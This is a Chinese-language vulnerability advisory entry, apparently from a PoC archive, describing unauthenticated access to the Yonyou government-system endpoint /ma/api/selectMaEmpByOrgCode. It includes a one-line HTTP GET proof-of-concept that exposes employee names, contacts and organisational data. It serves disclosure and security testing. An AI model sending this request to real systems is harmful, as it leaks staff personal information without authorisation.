---
title: 用友政务系统 /ma/api/selectMaEmpByOrgCode 未授权访问漏洞
cve: ''
severity: 高危
type: 未授权访问
vendor: 用友
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/bmcuJdGvaclja_DZRGRXEXHzb3Uja0KcnP6vEJ_19yuAJgQX0p8XrUfjIT1iayUhm42KZr2TXJ75F0JfReMs3v7XKjxLVrHz6a-DUxLNgNIQaLeOWwxBtiB20SzPKHpc
references:
- https://gobysec.net/updates#
---

# 用友政务系统 /ma/api/selectMaEmpByOrgCode 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bmcuJdGvaclja_DZRGRXEXHzb3Uja0KcnP6vEJ_19yuAJgQX0p8XrUfjIT1iayUhm42KZr2TXJ75F0JfReMs3v7XKjxLVrHz6a-DUxLNgNIQaLeOWwxBtiB20SzPKHpc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：未授权访问
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

用友政务系统是用友公司面向政府机构和事业单位开发的一体化政务管理平台，涵盖预算管理、财务管理、人力资源、资产管理等多个业务模块，广泛应用于各级政府部门和公共组织。该系统采用B/S架构，支持多级组织管理、工作流程自动化、数据统计分析等功能。其 /ma/api/selectMaEmpByOrgCode 接口存在未授权访问漏洞，未认证攻击者可直接调用该接口查询员工与组织信息，获取员工姓名、联系方式、组织架构等敏感数据，造成企业人员信息泄露。

## PoC

```http
GET /ma/api/selectMaEmpByOrgCode HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_用友政务系统-ma-api-selectmaempbyorgcode-未授权访问漏洞.http`](../../pocs/2026/2026_用友政务系统-ma-api-selectmaempbyorgcode-未授权访问漏洞.http)


## 参考链接

- https://gobysec.net/updates#
